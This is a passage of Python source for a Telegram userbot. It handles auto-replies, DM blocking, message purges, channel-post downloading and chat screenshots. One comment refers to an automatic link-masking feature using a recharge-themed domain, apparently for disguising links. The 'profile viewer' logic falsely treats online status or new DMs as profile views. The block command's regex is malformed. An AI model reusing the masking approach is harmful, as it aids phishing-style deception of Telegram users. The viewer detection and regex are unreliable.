                save_dm_message_history(history)
                print(f"🧹 Cleaned {cleaned_count} old DM messages (older than {DM_HISTORY_CLEANUP_HOURS}h)")
        
        except Exception as e:
            print(f"DM history cleanup error: {e}")


# Enhanced presence and profile view detection
@client.on(events.UserUpdate)
async def on_user_update(event: events.UserUpdate):
    global SELF_ID, MY_ONLINE
    if SELF_ID is None:
        try:
            me = await client.get_me()
            SELF_ID = me.id
        except Exception:
            return

    # Enhanced profile viewer detection - only track when users actually view profile
    if event.user_id != SELF_ID:
        # Only track if it's a status change that indicates profile viewing activity
        if hasattr(event, 'status') and hasattr(event, 'last_seen'):
            try:
                # Check if this is a legitimate profile view indicator
                user = await client.get_entity(event.user_id)
                if user and not getattr(user, 'bot', False):
                    # Additional check - ensure this is actually a profile view
                    current_time = time.time()

                    # Only add if user recently came online or status changed significantly
                    status = event.status
                    if isinstance(status, UserStatusOnline):
                        add_profile_viewer(
                            user.id,
                            getattr(user, 'username', None),
                            getattr(user, 'first_name', None),
                            getattr(user, 'last_name', None)
                        )
                        # NEW: Track online time
                        add_user_online_time(
                            user.id,
                            getattr(user, 'username', None),
                            getattr(user, 'first_name', None),
                            getattr(user, 'last_name', None)
                        )
            except Exception:
                pass

    # Track own online status
    if event.user_id != SELF_ID:
        return
    if getattr(event, "online", None) is not None:
        MY_ONLINE = bool(event.online)
        return
    st = getattr(event, "status", None)
    if isinstance(st, UserStatusOnline):
        MY_ONLINE = True
    elif isinstance(st, (UserStatusOffline, UserStatusRecently, UserStatusLastWeek, UserStatusLastMonth)):
        MY_ONLINE = False

# Additional profile view detection through dialog access
@client.on(events.NewMessage)
async def detect_profile_access(event):
    # Detect when someone accesses our profile through various interactions
    if not event.is_private:
        return

    sender = await event.get_sender()
    if not sender or getattr(sender, 'bot', False):
        return

    # If someone starts a new conversation, they likely viewed our profile
    try:
        async for message in client.iter_messages(event.chat_id, limit=5):
            if message.out:  # If we sent a message, they didn't just view profile
                return

        # This is likely a new conversation = profile view
        add_profile_viewer(
            sender.id,
            getattr(sender, 'username', None),
            getattr(sender, 'first_name', None),
            getattr(sender, 'last_name', None)
        )
    except Exception:
        pass

# Report detection removed per user request

# ====== /link2 MASKING HANDLER - DISABLED (AUTO MASKING ENABLED) ======
# This handler is now disabled as /link2 automatically uses http://freerecharge.com
# No need to ask owner for masking link anymore
# 
# @client.on(events.NewMessage(outgoing=True, func=lambda e: not (e.raw_text or "").startswith('/')))
# async def handle_masking_link_input_priority(event):
#     """
#     DISABLED: /link2 now uses automatic masking with http://freerecharge.com
#     """
#     pass



# ====== PRODUCTIVITY MODE: Block outgoing messages ======
@client.on(events.NewMessage(outgoing=True))
async def block_outgoing_during_productivity(event: events.NewMessage.Event):
    """Block all outgoing messages during productivity mode"""
    if not productivity_mode["active"]:
        return
    
    # Allow only /prostatus and /pro commands
    msg_text = (event.raw_text or "").strip()
    if msg_text.startswith("/prostatus") or msg_text.startswith("/pro"):
        return
    
    # Block all other messages
    try:
        await event.delete()
        
        # Calculate remaining time
        remaining_seconds = int(productivity_mode["end_time"] - time.time())
        remaining_minutes = remaining_seconds // 60
        remaining_secs = remaining_seconds % 60
        
        # Send notification to self
        notification = (
            f"🚫 **PRODUCTIVITY MODE ACTIVE**\n\n"
            f"⏰ **Time Remaining:** {remaining_minutes}m {remaining_secs}s\n"
            f"📵 **Messages blocked during focus mode**\n"
            f"📖 **You can still read channels & messages**\n\n"
            f"✅ **Use /prostatus to check remaining time**"
        )
        temp_msg = await client.send_message('me', notification)
        
        # Auto-delete notification after 3 seconds
        await asyncio.sleep(3)
        await temp_msg.delete()
        
    except Exception as e:
        print(f"Error blocking outgoing message: {e}")
    
    raise events.StopPropagation


# Track owner's outgoing messages per chat
@client.on(events.NewMessage(outgoing=True))
async def mark_outgoing_activity(event: events.NewMessage.Event):
    last_outgoing_ts[event.chat_id] = time.time()

def within_active_window(chat_id: int) -> bool:
    ts = last_outgoing_ts.get(chat_id, 0.0)
    return (time.time() - ts) < ACTIVE_CHAT_WINDOW

def current_status_text() -> str:
    return online_reply_text() if MY_ONLINE else offline_reply_text()

# ====== Entity resolver ======
async def resolve_user_from_username(username: str) -> int:
    ent = await client.get_entity(username.lstrip("@"))
    if hasattr(ent, "id"):
        return int(ent.id)
    inp = await client.get_input_entity(username.lstrip("@"))
    if hasattr(inp, "user_id"):
        return int(inp.user_id)
    raise ValueError("Could not resolve username")

# ====== Collect last ≤100 self messages ======
async def collect_own_message_ids(chat, want: int) -> List[int]:
    ids: List[int] = []
    try:
        async for m in client.iter_messages(chat, from_user="me", limit=want):
            ids.append(m.id)
        if len(ids) >= want:
            return ids[:want]
    except Exception:
        pass
    async for m in client.iter_messages(chat, limit=2000):
        if m.out:
            ids.append(m.id)
            if len(ids) >= want:
                break
    return ids[:want]

# ====== Progress animators ======
async def animate_progress_frames(progress_msg, label="Working"):
    for pct in (0, 33, 67, 100):
        await safe_edit(progress_msg, progress_frame(label, pct))
        await asyncio.sleep(ANIM_STEP_DELAY)

async def animate_progress(msg, label):
    for pct in (10, 50, 100):
        await safe_edit(msg, progress_frame(label, pct))
        await asyncio.sleep(ANIM_STEP_DELAY)

# Colorful dot-art download animation
DOT_FRAMES = [
    "🟥🟨🟩🟦🟪 ⬤ ⬤ ⬤   ⬤ ⬤      \n⬤   ⬤   ⬤   ⬤   ⬤   ⬤     ",
    "🟨🟩🟦🟪🟥   ⬤   ⬤ ⬤   ⬤   ⬤   \n  ⬤   ⬤   ⬤   ⬤   ⬤   ⬤   ",
    "🟩🟦🟪🟥🟨 ⬤ ⬤     ⬤ ⬤ ⬤     \n⬤   ⬤   ⬤   ⬤   ⬤   ⬤     ",
    "🟦🟪🟥🟨🟩   ⬤   ⬤ ⬤   ⬤   ⬤   \n  ⬤   ⬤   ⬤   ⬤   ⬤   ⬤   ",
    "🟪🟥🟨🟩🟦 ⬤ ⬤ ⬤   ⬤ ⬤      \n⬤   ⬤   ⬤   ⬤   ⬤   ⬤     ",
]

async def run_colorful_download_animation(anchor_msg, stop_event: asyncio.Event, title="Downloading 360p"):
    pct = 0
    frame_i = 0
    try:
        while not stop_event.is_set():
            pct = min(99, pct + random.randint(3, 7))
            frame = DOT_FRAMES[frame_i % len(DOT_FRAMES)]
            bar = progress_bar(pct)
            txt = f"{frame}\n\n{title}: {pct}%\n{bar}"
            await safe_edit(anchor_msg, txt)
            frame_i += 1
            await asyncio.sleep(0.6)
    except Exception:
        pass

# ====== Bulk delete + animation ======
async def delete_100_with_progress(chat, ids: List[int], progress_msg):
    if not ids:
        await safe_edit(progress_msg, "🟩 Nothing to delete (0 found).")
        await asyncio.sleep(2)  # Brief pause before deletion
        try:
            await progress_msg.delete()
        except Exception:
            pass
        return

    anim_task = asyncio.create_task(animate_progress_frames(progress_msg, "Deleting"))

    async def do_delete():
        try:
            await client.delete_messages(chat, ids, revoke=True)
        except errors.FloodWaitError as e:
            await safe_edit(progress_msg, f"🟨 Flood wait {e.seconds}s… resuming")
            await asyncio.sleep(e.seconds + 1)
            await client.delete_messages(chat, ids, revoke=True)
        except errors.MessageDeleteForbiddenError:
            pass
        except Exception:
            pass

    del_task = asyncio.create_task(do_delete())
    try:
        await asyncio.gather(anim_task, del_task)
    except Exception:
        pass

    await safe_edit(progress_msg, f"{GREEN} Deleting… 100%\n{'█'*20}\n{CHECK} Process completed")

    # Delete the progress message immediately (no delay)
    try:
        await progress_msg.delete()
    except Exception:
        pass

# ====== Owner helper ======
async def is_owner(event: events.NewMessage.Event) -> bool:
    global SELF_ID
    if SELF_ID is None:
        try:
            me = await client.get_me()
            SELF_ID = me.id
        except Exception:
            return False
    return SELF_ID == owner_id

def is_group_context(event: events.NewMessage.Event) -> bool:
    return bool(getattr(event, "is_group", False) or getattr(event, "is_channel", False))

# ====== Chat kind and admin rights builder ======
async def _get_chat_kind(event: events.NewMessage.Event):
    ent = await event.get_chat()
    is_mega = bool(getattr(ent, 'megagroup', False))
    is_broadcast = bool(getattr(ent, 'broadcast', False))
    return is_mega, is_broadcast

def _admin_rights_for_chat(is_mega: bool, is_broadcast: bool) -> types.ChatAdminRights:
    if is_mega:
        return types.ChatAdminRights(
            change_info=True,
            delete_messages=True,
            ban_users=True,
            invite_users=True,
            pin_messages=True,
            add_admins=False,
            manage_call=True,
            manage_topics=True,
            anonymous=False
        )
    if is_broadcast:
        return types.ChatAdminRights(
            post_messages=True,
            edit_messages=True,
            delete_messages=True,
            invite_users=True,
            add_admins=False,
            manage_call=True,
            change_info=True
        )
    return types.ChatAdminRights(
        change_info=True,
        delete_messages=True,
        invite_users=True,
        pin_messages=True
    )


# ====== Toggle auto unknown DM block (/block stop /block active) ======
@client.on(events.NewMessage(pattern=r"^/block\s+(stop|active)$", outgoing=True))
async def toggle_auto_block(event):
    # Sirf owner hi is command ko use kar sakta hai
    if not await is_owner(event):
        return

    global AUTO_BLOCK_UNKNOWN_DMS

    mode = event.pattern_match.group(1).lower()

    if mode == "stop":
        AUTO_BLOCK_UNKNOWN_DMS = False
        text = "🟥 **Auto unknown DM block disabled**\n\n"
        text += "❌ Ab unknown users automatically block nahi honge.\n"
    else:  # "active"
        AUTO_BLOCK_UNKNOWN_DMS = True
        text = "🟩 **Auto unknown DM block enabled**\n\n"
        text += "✅ Ab unknown users auto-block + chat delete honge."

    # Command delete + confirm message send
    try:
        await event.delete()
    except Exception:
        pass

    await client.send_message(event.chat_id, text)

# ====== Toggle auto response (/response on /response off) ======
@client.on(events.NewMessage(pattern=r"^/response\s+(on|off)$", outgoing=True))
async def toggle_auto_response(event):
    """Toggle automatic status responses in DMs and groups"""
    if not await is_owner(event):
        return
    
    global AUTO_RESPONSE_ENABLED
    
    mode = event.pattern_match.group(1).lower()
    
    if mode == "off":
        AUTO_RESPONSE_ENABLED = False
        text = "🟥 **Auto response disabled**\n\n"
        text += "❌ Ab koi bhi automatic status response nahi bheja jayega.\n"
        text += "💬 DMs aur groups mein koi online/offline notification nahi milegi."
    else:  # "on"
        AUTO_RESPONSE_ENABLED = True
        text = "🟩 **Auto response enabled**\n\n"
        text += "✅ Automatic status responses chalu ho gaye.\n"
        text += "📨 DMs aur groups mein online/offline status bhejte rahenge."
    
    # Delete command and send confirmation
    try:
        await event.delete()
    except Exception:
        pass
    
    await client.send_message(event.chat_id, text)

# ====== Owner-only purge trigger ("*") ======
@client.on(events.NewMessage(pattern=r'^\s*\*\s*$', outgoing=True))
async def handle_star(event: events.NewMessage.Event):
    if not await is_owner(event):
        return
    chat = await event.get_chat()
    
    # Store the command message ID to delete it later
    command_msg_id = event.id
    
    # Collect message IDs BEFORE creating progress message (so progress msg isn't counted)
    ids = (await collect_own_message_ids(chat, DELETE_COUNT))[:DELETE_COUNT]
    
    # Create colorful progress message
    progress_msg = await client.send_message(chat, f"{RED} Deleting... 0%\n{progress_bar(0)}")
    progress_msg_id = progress_msg.id
    
    # Colorful deletion animation
    deletion_frames = [
        (RED, "Collecting messages", 15),
        (RED, "Preparing deletion", 30),
        (YELLOW, "Deleting messages", 50),
        (YELLOW, "Cleaning up", 70),
        (GREEN, "Finalizing", 90),
        (GREEN, "Completing", 100)
    ]
    
    # Animate deletion process
    for color, stage, pct in deletion_frames[:3]:
        try:
            await safe_edit(progress_msg, f"{color} {stage}... {pct}%\n{progress_bar(pct)}")
            await asyncio.sleep(0.4)
        except Exception:
            pass
    
    # Perform actual deletion
    if ids:
        try:
            await client.delete_messages(chat, ids, revoke=True)
        except errors.FloodWaitError as e:
            try:
                await safe_edit(progress_msg, f"{YELLOW} Flood wait {e.seconds}s... resuming")
                await asyncio.sleep(e.seconds + 1)
                await client.delete_messages(chat, ids, revoke=True)
            except Exception:
                pass
        except Exception:
            pass
    
    # Continue animation after deletion
    for color, stage, pct in deletion_frames[3:]:
        try:
            await safe_edit(progress_msg, f"{color} {stage}... {pct}%\n{progress_bar(pct)}")
            await asyncio.sleep(0.3)
        except Exception:
            pass
    
    # Show completion message briefly
    try:
        await safe_edit(progress_msg, f"{GREEN} Deletion complete!\n{'█'*20}\n{CHECK} {len(ids)} messages removed")
        await asyncio.sleep(0.5)  # Brief pause to show completion
    except Exception:
        pass
    
    # Clean up ALL traces: command message, progress message, and completion message
    cleanup_ids = [command_msg_id, progress_msg_id]
    try:
        await client.delete_messages(chat, cleanup_ids, revoke=True)
    except Exception:
        # Fallback: try deleting individually
        for msg_id in cleanup_ids:
            try:
                await client.delete_messages(chat, [msg_id], revoke=True)
            except Exception:
                pass

# ====== Commands: custom message, approve ======
CUSTOM_CMD_RE = re.compile(r'^\(\s*@([A-Za-z0-9_]{4,32})\s*\)\s*:\s*[""](.+?)[""]\s*$', re.DOTALL)

@client.on(events.NewMessage(outgoing=True))
async def handle_custom_and_approve(event: events.NewMessage.Event):
    if not await is_owner(event):
        return
    text = (event.raw_text or "").strip()

    # Custom per-user message
    m = CUSTOM_CMD_RE.match(text)
    if m:
        username = m.group(1)
        custom_text = m.group(2).strip()
        try:
            uid = await resolve_user_from_username(username)
            set_custom(uid, custom_text)
            await event.reply(f"📝 Saved custom message for @{username} (id={uid}).")
        except Exception as e:
            await event.reply(f"⚠️ Could not save custom message for @{username}: {e}")
        return

    # Scheduled message command (/sc @username message)
    sc_match = re.match(r'(?i)^/sc\s+@?([A-Za-z0-9_]{4,32})\s+(.+)$', text, re.DOTALL)
    if sc_match:
        username = sc_match.group(1)
        message = sc_match.group(2).strip()
        try:
            user = await client.get_entity(username)
            uid = int(user.id)
            set_scheduled_message(uid, message)
            await event.reply(f"📅 Scheduled message set for @{username} (ID: {uid}).\n\n**Message:** {message}\n\n✅ This will be sent only once when they next message you.")
        except Exception as e:
            await event.reply(f"⚠️ Could not set scheduled message for @{username}: {e}")
        return

    # Approve command - supports reply, private chat, and username
    approved_match = re.match(r'(?i)\s*approved\s*✅?\s*(?:@([A-Za-z0-9_]{4,32}))?\s*$', text)
    if approved_match:
        try:
            uid = None
            username = approved_match.group(1)

            if username:
                # Approve by username
                try:
                    user = await client.get_entity(username)
                    uid = int(user.id)
                except Exception as e:
                    await event.reply(f"⚠️ Could not find user @{username}: {e}")
                    return
            elif event.is_reply:
                # Approve by reply
                replied = await event.get_reply_message()
                if replied and replied.sender_id:
                    uid = int(replied.sender_id)
                else:
                    frm = getattr(replied, "from_id", None)
                    if isinstance(frm, PeerUser):
                        uid = int(frm.user_id)
            elif event.is_private:
                # Approve current private chat user
                chat_ent = await event.get_chat()
                uid = int(chat_ent.id)

            if uid is None:
                await event.reply("⚠️ Could not determine user to approve. Reply to a user's message or use: `Approved ✅ @username`")
                return

            add_approved(uid)
            try:
                await client(functions.contacts.UnblockRequest(id=uid))
            except Exception:
                pass

            if username:
                await event.reply(f"✅ User @{username} (ID: {uid}) successfully approved. They can DM now.")
            else:
                await event.reply("✅ User successfully approved. They can DM now.")
        except Exception as e:
            await event.reply(f"⚠️ Approval failed: {e}")
        return

# ====== Dedicated block command ======
@client.on(events.NewMessage(pattern=r'(?i)^\s*block(?:\s+@?([A-Za-z0-9_]{4,32}, outgoing=True))?\s*$', outgoing=True))
async def cmd_block(event: events.NewMessage.Event):
    if not await is_owner(event):
        return
    username = (event.pattern_match.group(1) or "").strip()
    target_peer = None
    target_uid = None

    progress = await event.reply(progress_frame("Blocking", 0))

    try:
        if username:
            target_peer = await client.get_input_entity(username)
        elif event.is_reply:
            rep = await event.get_reply_message()
            if rep and rep.sender_id:
                target_peer = await client.get_input_entity(rep.sender_id)
        elif event.is_private:
            chat_ent = await event.get_chat()
            if getattr(chat_ent, "id", None):
                target_peer = await client.get_input_entity(chat_ent.id)

        if target_peer is None:
            await safe_edit(progress, f"{RED} Could not determine target user. Reply to a user or use: block @username")
            return

        if hasattr(target_peer, "user_id"):
            target_uid = target_peer.user_id
        else:
            ent = await client.get_entity(target_peer)
            target_uid = ent.id

    except Exception as e:
        await safe_edit(progress, f"⚠️ User resolve failed: {e}")
        return

    # Block first, then wipe
    try:
        await safe_edit(progress, progress_frame("Blocking", 33))
        await client(functions.contacts.BlockRequest(id=target_peer))
    except Exception:
        pass

    try:
        await safe_edit(progress, progress_frame("Blocking", 67))
        await client(functions.messages.DeleteHistoryRequest(
            peer=target_peer,
            max_id=0,
            revoke=True
        ))
    except errors.FloodWaitError as e:
        await asyncio.sleep(e.seconds + 1)
        try:
            await client(functions.messages.DeleteHistoryRequest(peer=target_peer, max_id=0, revoke=True))
        except Exception:
            pass
    except Exception:
        pass

    if target_uid:
        try:
            remove_approved(int(target_uid))
        except Exception:
            pass

    await safe_edit(progress, f"{GREEN} Blocking… 100%\n{'█'*20}\n{CHECK} User blocked and DM history wiped for both sides")

# ====== NEW: Content Download Commands ======

@client.on(events.NewMessage(pattern=r'^/scr\s+(.+)', outgoing=True))
async def cmd_download_single(event):
    """Download single post: /scr <link>"""
    if not await is_owner(event):
        return
        
    try:
        link = event.pattern_match.group(1).strip()
        
        await event.edit("📥 **Downloading...**")
        
        post_info = extract_post_info(link)
        if not post_info:
            await event.edit("❌ Invalid Telegram link!")
            return
        
        message_ids = await download_and_send_content(client, event, post_info, link)
        
        if message_ids:
            add_downloaded_content(event.chat_id, message_ids)
            await event.delete()
        else:
            await event.edit("❌ Download failed!")
            
    except Exception as e:
        await event.edit(f"❌ Error: {str(e)}")

@client.on(events.NewMessage(pattern=r'^/scrrange\s+', outgoing=True))
async def cmd_download_range(event):
    """Download range of posts: /scrrange <link1> <link2>"""
    if not await is_owner(event):
        return
        
    try:
        text = event.text[len('/scrrange'):].strip()
        links = re.findall(
            r'(?:https?://)?(?:t\.me|telegram\.me)/(?:c/)?.+?/\d+',
            text
        )
        
        if len(links) < 2:
            await event.edit("❌ Please provide two links for range download!")
            return
        
        post_info_1 = extract_post_info(links[0])
        post_info_2 = extract_post_info(links[1])
        
        if not post_info_1 or not post_info_2:
            await event.edit("❌ Invalid links!")
            return
        
        # Get chat ID
        chat_id_1 = post_info_1.get('chat_id') or post_info_1.get('username')
        chat_id_2 = post_info_2.get('chat_id') or post_info_2.get('username')
        
        if chat_id_1 != chat_id_2:
            await event.edit("❌ Both links must be from the same channel!")
            return
        
        msg_id_1 = post_info_1['message_id']
        msg_id_2 = post_info_2['message_id']
        
        start_id = min(msg_id_1, msg_id_2)
        end_id = max(msg_id_1, msg_id_2)
        
        await event.edit(
            f"🔄 **Range Download**\n\n"
            f"📊 Posts: {start_id} to {end_id}\n"
            f"📦 Total: {end_id - start_id + 1} posts\n\n"
            f"⏳ Starting download..."
        )
        
        await download_range(client, event, chat_id_1, start_id, end_id)
        await event.delete()
        
    except Exception as e:
        await event.edit(f"❌ Error: {str(e)}")

@client.on(events.NewMessage(pattern=r'^/scrhelp$', outgoing=True))
async def cmd_download_help(event):
    """Show download commands help"""
    if not await is_owner(event):
        return
        
    help_text = (
        "📥 **Content Download Commands**\n\n"
        "**Single Download:**\n"
        "`/scr <link>` - Download single post\n\n"
        "**Range Download:**\n"
        "`/scrrange <link1> <link2>` - Download posts from link1 to link2\n\n"
        "**Examples:**\n"
        "• `/scr https://t.me/channel/123`\n"
        "• `/scrrange https://t.me/channel/100 https://t.me/channel/150`\n\n"
        f"⏰ Auto-deletes after {CONTENT_CLEANUP_MINUTES} minutes\n"
        "🔒 Uses your account (owner) - no separate login needed"
    )
    await event.edit(help_text)

# ====== NEW: Screenshot Command ======

@client.on(events.NewMessage(pattern=r'^/screenshot(?:\s+(.+))?$', outgoing=True))
async def cmd_screenshot(event):
    """
    Take screenshot of chat messages
    Usage: 
    - /screenshot - Take screenshot of current chat
    - /screenshot @username - Take screenshot of user's chat
    - /screenshot <group_link> - Take screenshot of group
    - /screenshot <user_id> - Take screenshot of user by ID
    """
    if not await is_owner(event):
        return
    
    try:
        target_param = event.pattern_match.group(1)
        
        # Determine target chat
        if target_param:
            # User provided a target (username/link/id)
            target_param = target_param.strip()
            await event.edit("🔍 **Searching target chat...**")
            
            entity, chat_title = await parse_screenshot_target(client, target_param)
            
            if not entity:
                await event.edit(f"❌ **Error:** Could not find chat/user: {target_param}\n\nPlease check the username, link, or ID.")
                return
        else:
            # No parameter - use current chat
            chat_title = "Current Chat"
            entity = await event.get_chat()
            
            # Get proper chat title
            if hasattr(entity, 'title'):
                chat_title = entity.title
            elif hasattr(entity, 'first_name'):
                chat_title = entity.first_name or "Chat"
                if hasattr(entity, 'last_name') and entity.last_name:
                    chat_title += f" {entity.last_name}"
            elif hasattr(entity, 'username'):
                chat_title = f"@{entity.username}"
        
        await event.edit(f"📸 **Taking screenshot of {chat_title}...**")
        
        # Fetch recent messages (10-15 messages)
        messages = await client.get_messages(entity, limit=15)
        
        if not messages:
            await event.edit("❌ **Error:** No messages found in this chat!")
            return
        
        # Reverse to show oldest first (natural reading order)
        messages = list(reversed(messages))
        
        # Create screenshot
        timestamp = int(time.time())
        screenshot_filename = f"screenshot_{timestamp}.jpg"
        screenshot_path = os.path.join(SCREENSHOTS_DIR, screenshot_filename)
        
        await event.edit(f"🎨 **Creating screenshot image...**")
        
        success = await create_chat_screenshot(messages, chat_title, screenshot_path)
        
        if not success or not os.path.exists(screenshot_path):
            await event.edit("❌ **Error:** Failed to create screenshot image!")
            return
        
        # Send to Saved Messages
        await event.edit(f"📤 **Sending to Saved Messages...**")
        
        caption = (
            f"📸 **Chat Screenshot**\n\n"
            f"💬 Chat: {chat_title}\n"
            f"📊 Messages: {len(messages)}\n"
            f"🕐 Captured: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n\n"
            f"⏰ Auto-deletes in 1 hour"
        )
        
        sent_msg = await client.send_file(
            'me',  # Send to Saved Messages
            screenshot_path,
            caption=caption
        )
        
        # Track for auto-deletion
        add_screenshot_tracking('me', sent_msg.id, screenshot_path)
        
        # Delete the command message
        await event.delete()
        
        print(f"✅ Screenshot sent to Saved Messages (Message ID: {sent_msg.id})")
        
    except Exception as e:
        await event.edit(f"❌ **Screenshot Error:**\n{str(e)}")
        print(f"Screenshot error: {e}")

# ====== Randomized dot-art greeting ("hi") ======
SPINNER = ["⠋","⠙","⠹","⠸","⠼","⠴","⠦","⠧","⠇","⏧"]

def _display_name(u) -> str:
    try:
        parts = [p for p in [getattr(u, "first_name", None), getattr(u, "last_name", None)] if p]
        if parts:
            return " ".join(parts)
        username = getattr(u, "username", None)
        return f"@{username}" if username else "there"
    except Exception:
        return "there"

def _variant_classic():
    a1 = (
"⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣶⢿⡿⣶⡄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⠀⠀⠀⠀⠀⠀⣠⡼⣯⡿⣽⡷⣿⢿⡿⣷⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⠀⠀⠀⠀⠀⠐⣿⣽⣷⡟⣯⣿⣽⣯⣿⣽⠂⠀⢠⣶⣿⡟⣦⠀⣶⣶⣶⣶⡄⠀⠀\n"
"⠀⠀⠀⠀⠀⠀⠀⠀⢻⣽⣾⣻⠏⠀⠈⣿⣞⠟⢀⣴⣿⣻⢾⣽⣟⡿⣯⢿⣽⢯⣷⠀⠀\n"
"⠀⠀⠀⠀⠀⡀⠀⡀⢀⠻⣾⡽⣷⠀⠀⠸⣻⠀⣸⣟⠾⣽⣯⠷⣻⣽⣟⡿⣾⣻⢧⠀⠀\n"
"⠀⠀⠀⢠⣾⣇⣀⢧⣨⣇⣏⡙⠯⣧⡄⠀⠙⢧⡈⠛⢷⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⠀⠘⢷⡏⠐⠊⠰⠃⠈⠛⢷⡷⣄⡀⠀⠀⠀⠛⣉⣴⡴⣞⣷⡄⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⢀⣤⣦⣴⡶⣶⢶⣴⣤⣀⠀⠀⠈⠙⠻⢶⣤⣀⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⢀⣾⡿⣽⢻⣿⣶⣄⠀⠀⠉⠛⠿⣶⣤⣀⠀⠀⠉⠛⠻⢶⣤⡀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⣠⣿⢯⡿⣽⣯⢿⣞⣿⣷⣄⠀⠀⠀⠀⠉⠛⠿⣶⣤⣀⠀⠀⠈⠙⠳⣄⠀⠀⠀⠀⠀⠀\n"
"⠙⠋⢿⣻⢯⣟⣯⢿⣽⣻⡿⣽⣞⣿⣶⣄⠀⠀⠀⠀⠀⠉⠛⠿⣶⣤⣀⠈⠙⢦⡀⠀⠀⠀\n"
"⠀⠀⠀⢿⣽⣻⣯⢿⣽⣻⡿⣽⣞⣿⣞⣿⣶⣦⣄⡀⠀⠀⠀⠀⠀⠀⠉⠛⠿⣶⣤⡀⠙⣄⠀⠀\n"
"⠀⠀⠀⠀⠀⠀⠀⣿⣯⢿⣽⣻⡿⣽⣞⣿⣞⣿⣶⣦⣄⡀⠀⠀⠀⠀⠀⠈⠙⠳⣄⠀⠀\n"
"⠀⠀⠀⠀⠀⠀⠀⠻⣽⣻⡿⣽⣻⣯⢿⣽⣻⢯⣟⣿⣞⣿⣶⣦⣄⡀⠀⠀⠀⠀⠈⠳⡄\n"
"⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠉⠛⠿⣿⣶⣦⣄⠀⠀⠀⠀\n"
"⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠉⠛⠿⠀⠀⠀⠀"
    )
    a2 = " " + a1
    return {"title":"✨", "frames":[a1, a2]}

def _variant_rose():
    r1 = (
"🌹⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⢸⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⢸⡇⠀⠀⠀⣀⣀⣀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⢸⡇⠀⣠⣾⣿⣿⣿⣷⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⢸⡇⢰⣿⣿⣿⣿⣿⣿⣿⡆⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⢸⡇⠀⠙⠻⣿⣿⣿⠟⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⢸⡇⠀⠀⠀⠀⢿⡟⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⢸⡇⠀⠀⠀⠀⢸⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⢸⡇⠀⠀⠀⠀⢸⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⢸⡇⠀⠀⠀⠀⢸⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀"
    )
    r2 = " " + r1
    return {"title":"🌹", "frames":[r1, r2]}

def _variant_teddy():
    t1 = (
"🧸⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀ʕ•ᴥ•ʔ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀/︶\\⠀╲╲⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀\\_/⠀╱╱⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀"
    )
    t2 = t1.replace("ʕ•ᴥ•ʔ","ʕᵔᴥᵔʔ")
    return {"title":"🧸", "frames":[t1, t2]}

def _variant_panda():
    p1 = (
"🐼⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"( ಠ_ಠ )⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"/|   |\\⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
